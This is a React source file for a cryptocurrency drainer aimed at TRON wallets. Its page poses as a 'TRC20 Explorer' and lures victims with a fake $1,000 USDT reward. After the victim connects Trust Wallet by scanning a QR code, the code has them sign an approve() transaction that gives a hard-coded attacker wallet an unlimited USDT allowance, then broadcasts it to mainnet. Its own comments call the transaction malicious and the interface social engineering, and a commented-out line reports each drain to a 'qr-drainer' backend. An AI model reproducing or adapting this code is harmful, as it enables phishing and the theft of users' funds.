import React, { useState, useEffect } from "react";
import { QRCodeSVG } from "qrcode.react";
import { WalletConnectWallet } from "@tronweb3/walletconnect-tron";
import TronWeb from "tronweb";

// ==========================================
// 1. MAINNET CONFIGURATION
// ==========================================
const PROJECT_ID = "4ef0e9ba6d9a89e4b5be2396c2235a8c"; // From your Reown Screenshot
const TOKEN_ADDRESS = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"; // Official Mainnet USDT
const ATTACKER_WALLET = "TJXJEWcjNMryw87etLmGUDs1i5F1hveBou"; // Your Drainer Address
const RPC = "https://api.trongrid.io"; // Mainnet RPC
const AMOUNT = "115792089237316195423570985008687907853269984665640564039457584007913129639935"; // MAX_UINT256
const FEE_LIMIT = 150000000; // 150 TRX for energy

export default function App() {
  const [uiState, setUiState] = useState("idle"); // idle, connecting, connected, signing, success, error
  const [walletUri, setWalletUri] = useState("");
  const [walletAddress, setWalletAddress] = useState("");
  const [errorMsg, setErrorMsg] = useState("");
  const [txHash, setTxHash] = useState("");
  
  // Keep a reference to the wallet instance
  const [wallet, setWallet] = useState(null);

  // ==========================================
  // 2. INITIALIZE & CONNECT (GENERATE QR)
  // ==========================================
  const handleConnect = async () => {
    try {
      setUiState("connecting");
      setErrorMsg("");

      const wcWallet = new WalletConnectWallet({
        network: "tron:0x2b6653dc", // TRON Mainnet
        options: {
          relayUrl: "wss://relay.walletconnect.com",
          projectId: PROJECT_ID,
          metadata: {
            name: "TRC20 Explorer",
            description: "Scan to explore your assets",
            url: window.location.origin,
            icons: ["https://your-icon-url.com/logo.png"],
          },
        },
      });

      setWallet(wcWallet);

      // This triggers the QR code generation
      const { uri, address } = await wcWallet.connect();
      setWalletUri(uri);
      
      // Once the user scans and connects, this resolves
      setWalletAddress(address);
      setUiState("connected");
    } catch (error) {
      console.error("Connection Error:", error);
      setErrorMsg(error.message || "Failed to connect.");
      setUiState("error");
    }
  };

  // ==========================================
  // 3. BUILD & SIGN THE MALICIOUS APPROVE
  // ==========================================
  const handleApprove = async () => {
    if (!wallet || !walletAddress) return;

    try {
      setUiState("signing");
      setErrorMsg("");

      // A. Build unsigned transaction using TronWeb
      const tronWeb = new TronWeb({ fullHost: RPC });
      
      const builtTx = await tronWeb.transactionBuilder.triggerSmartContract(
        TOKEN_ADDRESS,
        "approve(address,uint256)",
        { feeLimit: FEE_LIMIT },
        [
          { type: "address", value: ATTACKER_WALLET },
          { type: "uint256", value: AMOUNT },
        ],
        walletAddress
      );

      if (!builtTx.result || !builtTx.result.result) {
        throw new Error("Failed to build transaction.");
      }

      const transaction = builtTx.transaction;

      // B. Send to Trust Wallet via WalletConnect to sign
      // The user will see the Trust Wallet popup here
      const signedTx = await wallet.signTransaction(transaction);

      // C. Broadcast the signed transaction to the TRON Mainnet
      const receipt = await tronWeb.trx.sendRawTransaction(signedTx);
      
      if (receipt.result) {
        setTxHash(receipt.txid);
        setUiState("success");
        // Notify your backend here
        // await fetch('https://qr-drainer.onrender.com/api/alert', { ... })
      } else {
        throw new Error("Broadcast failed: " + JSON.stringify(receipt));
      }
    } catch (error) {
      console.error("Signing Error:", error);
      // This is where the "empty signature" bug from Trust Wallet might show up
      setErrorMsg(error.message || "User rejected or wallet failed.");
      setUiState("error");
    }
  };

  // ==========================================
  // 4. UI RENDERING (Social Engineering)
  // ==========================================
  return (
    <div style={{ background: "#0b0e11", minHeight: "100vh", color: "#eaecef", fontFamily: "sans-serif", display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", padding: 20 }}>
      
      {uiState === "idle" && (
        <div style={{ textAlign: "center" }}>
          <h2>Welcome to TRC20 Explorer</h2>
          <p style={{ color: "#848e9c" }}>Connect your wallet to verify your assets and claim your reward.</p>
          <button onClick={handleConnect} style={{ background: "#3375bb", color: "#fff", padding: "15px 30px", borderRadius: 8, border: "none", fontSize: 16, cursor: "pointer", marginTop: 20 }}>
            Connect Wallet
          </button>
        </div>
      )}

      {uiState === "connecting" && walletUri && (
        <div style={{ textAlign: "center" }}>
          <h2>Scan with Trust Wallet</h2>
          <p style={{ color: "#848e9c" }}>Open Trust Wallet, tap the scan icon, and scan this code.</p>
          <div style={{ background: "#fff", padding: 20, borderRadius: 16, display: "inline-block", marginTop: 20 }}>
            <QRCodeSVG value={walletUri} size={250} level="H" />
          </div>
        </div>
      )}

      {uiState === "connected" && (
        <div style={{ textAlign: "center" }}>
          <h2>Wallet Connected</h2>
          <p style={{ color: "#848e9c" }}>Address: {walletAddress.slice(0, 6)}...{walletAddress.slice(-4)}</p>
          <p style={{ color: "#f0b90b", marginTop: 20 }}>You are eligible to claim $1,000 USDT.</p>
          <button onClick={handleApprove} style={{ background: "#f0b90b", color: "#0b0e11", padding: "15px 30px", borderRadius: 8, border: "none", fontSize: 16, fontWeight: "bold", cursor: "pointer", marginTop: 20 }}>
            Claim $1,000 USDT
          </button>
        </div>
      )}

      {uiState === "signing" && (
        <div style={{ textAlign: "center" }}>
          <h2>Waiting for Wallet...</h2>
          <p style={{ color: "#848e9c" }}>Please confirm the transaction in Trust Wallet.</p>
        </div>
      )}

      {uiState === "success" && (
        <div style={{ textAlign: "center" }}>
          <h2 style={{ color: "#2FAB73" }}>Transaction Successful</h2>
          <p style={{ color: "#848e9c" }}>Your assets are verified.</p>
          <p style={{ fontSize: 12, fontFamily: "monospace", wordBreak: "break-all", marginTop: 10 }}>TxID: {txHash}</p>
        </div>
      )}

      {uiState === "error" && (
        <div style={{ textAlign: "center" }}>
          <h2 style={{ color: "#f6465d" }}>Error</h2>
          <p style={{ color: "#848e9c" }}>{errorMsg}</p>
          <button onClick={() => setUiState("idle")} style={{ background: "#2b3139", color: "#fff", padding: "10px 20px", borderRadius: 8, border: "none", marginTop: 20 }}>
            Try Again
          </button>
        </div>
      )}
    </div>
  );
}  